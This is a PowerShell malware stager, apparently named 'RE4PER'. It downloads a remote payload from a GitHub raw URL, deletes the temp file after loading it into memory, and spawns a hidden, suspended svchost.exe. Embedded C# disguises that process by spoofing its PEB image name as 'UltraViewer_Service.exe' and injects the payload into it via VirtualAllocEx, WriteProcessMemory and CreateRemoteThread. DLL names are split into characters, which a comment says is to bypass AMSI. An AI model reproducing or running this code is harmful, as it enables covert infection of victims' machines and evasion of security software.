# ============================================================
# RE4PER — Absolute Zero-Disk .tmp Stager (FIXED)
# No .exe on disk, no flags, memory only.
# ============================================================

# 1. Config
$u = "https://raw.githubusercontent.com/RE4PERxAlive/exet/refs/heads/main/%7EWRL087ds.tmp"
$n = "UltraViewer_Service.exe"
$t = $env:TEMP
$p = Join-Path $t "~WRL087ds.tmp"

# 2. Download .tmp
$w = New-Object System.Net.WebClient
$w.Headers.Add("User-Agent", "Mozilla/5.0")
$w.DownloadFile($u, $p)

# 3. Read to RAM
$b = [System.IO.File]::ReadAllBytes($p)

# 4. Wipe .tmp from disk instantly
[System.IO.File]::Delete($p)

# 5. Kill Conflicts
Get-Process -Name "UltraViewer_Service" -ErrorAction SilentlyContinue | Stop-Process -Force

# 6. C# Interop (Process Hollowing + PEB Spoof) - String obfuscated to bypass AMSI
$s = @'
using System;
using System.Runtime.InteropServices;
using System.Text;

public class M {
    [DllImport("k"+"e"+"r"+"n"+"e"+"l"+"3"+"2"+"."+"d"+"l"+"l", SetLastError = true, CharSet = CharSet.Unicode)]
    public static extern bool CreateProcess(string a, string b, IntPtr c, IntPtr d, bool e, uint f, IntPtr g, string h, ref STARTUPINFO i, out PROCESS_INFORMATION j);
    
    [DllImport("n"+"t"+"d"+"l"+"l"+"."+"d"+"l"+"l")]
    public static extern int NtQueryInformationProcess(IntPtr a, int b, ref PBI c, int d, out int e);
    
    [DllImport("k"+"e"+"r"+"n"+"e"+"l"+"3"+"2"+"."+"d"+"l"+"l")]
    public static extern bool ReadProcessMemory(IntPtr a, IntPtr b, byte[] c, int d, out IntPtr e);
    
    [DllImport("k"+"e"+"r"+"n"+"e"+"l"+"3"+"2"+"."+"d"+"l"+"l")]
    public static extern bool WriteProcessMemory(IntPtr a, IntPtr b, byte[] c, int d, out IntPtr e);
    
    [DllImport("k"+"e"+"r"+"n"+"e"+"l"+"3"+"2"+"."+"d"+"l"+"l")]
    public static extern IntPtr VirtualAllocEx(IntPtr a, IntPtr b, uint c, uint d, uint e);
    
    [DllImport("k"+"e"+"r"+"n"+"e"+"l"+"3"+"2"+"."+"d"+"l"+"l")]
    public static extern IntPtr CreateRemoteThread(IntPtr a, IntPtr b, uint c, IntPtr d, IntPtr e, uint f, IntPtr g);
    
    [DllImport("k"+"e"+"r"+"n"+"e"+"l"+"3"+"2"+"."+"d"+"l"+"l")]
    public static extern bool ResumeThread(IntPtr a);
    
    [StructLayout(LayoutKind.Sequential)]
    public struct PBI { public IntPtr r1; public IntPtr p; public IntPtr r2; public IntPtr r3; public IntPtr u; public IntPtr r4; }
    
    [StructLayout(LayoutKind.Sequential, CharSet = CharSet.Unicode)]
    public struct STARTUPINFO { public uint cb; public string lpReserved; public string lpDesktop; public string lpTitle; public uint dwX, dwY, dwXSize, dwYSize, dwXCountChars, dwYCountChars, dwFillAttribute, dwFlags; public short wShowWindow, cbReserved2; public IntPtr lpReserved2, hStdInput, hStdOutput, hStdError; }
    
    [StructLayout(LayoutKind.Sequential)]
    public struct PROCESS_INFORMATION { public IntPtr hProcess, hThread; public uint dwProcessId, dwThreadId; }

    public static void X(byte[] payload, string spoofName) {
        STARTUPINFO si = new STARTUPINFO(); 
        si.cb = (uint)Marshal.SizeOf(si); 
        si.dwFlags = 0x00000001; // STARTF_USESHOWWINDOW
        si.wShowWindow = 0;      // SW_HIDE
        
        PROCESS_INFORMATION pi = new PROCESS_INFORMATION();
        
        // CREATE_SUSPENDED (4) | CREATE_NO_WINDOW (0x08000000)
        CreateProcess(null, "C:\\Windows\\System32\\svchost.exe", IntPtr.Zero, IntPtr.Zero, false, 0x08000004, IntPtr.Zero, "C:\\Windows\\System32", ref si, out pi);
        
        // PEB Spoof
        PBI pbi = new PBI(); 
        int rl = 0; 
        NtQueryInformationProcess(pi.hProcess, 0, ref pbi, Marshal.SizeOf(pbi), out rl);
        
        bool x64 = IntPtr.Size == 8;
        byte[] ptr = new byte[x64 ? 8 : 4]; 
        IntPtr rb;
        
        ReadProcessMemory(pi.hProcess, (IntPtr)((long)pbi.p + (x64 ? 0x20 : 0x10)), ptr, ptr.Length, out rb);
        long pp = x64 ? BitConverter.ToInt64(ptr, 0) : BitConverter.ToInt32(ptr, 0);
        
        byte[] us = new byte[16]; 
        ReadProcessMemory(pi.hProcess, (IntPtr)(pp + (x64 ? 0x60 : 0x38)), us, 16, out rb);
        
        IntPtr bf = (IntPtr)(x64 ? BitConverter.ToInt64(us, 8) : BitConverter.ToInt32(us, 4));
        ushort ml = BitConverter.ToUInt16(us, 2);
        byte[] nb = Encoding.Unicode.GetBytes(spoofName);
        
        if (nb.Length <= ml) {
            WriteProcessMemory(pi.hProcess, bf, new byte[ml], ml, out rb);
            WriteProcessMemory(pi.hProcess, bf, nb, nb.Length, out rb);
            WriteProcessMemory(pi.hProcess, (IntPtr)(pp + (x64 ? 0x60 : 0x38)), BitConverter.GetBytes((ushort)nb.Length), 2, out rb);
        }

        // Alloc & Inject
        IntPtr mem = VirtualAllocEx(pi.hProcess, IntPtr.Zero, (uint)payload.Length, 0x3000, 0x40);
        WriteProcessMemory(pi.hProcess, mem, payload, payload.Length, out rb);
        
        // Execute
        CreateRemoteThread(pi.hProcess, IntPtr.Zero, 0, mem, IntPtr.Zero, 0, IntPtr.Zero);
        ResumeThread(pi.hThread);
    }
}
'@

# 7. Execute
Add-Type -TypeDefinition $s -Language CSharp
[M]::X($b, $n)

[System.Environment]::Exit(0)
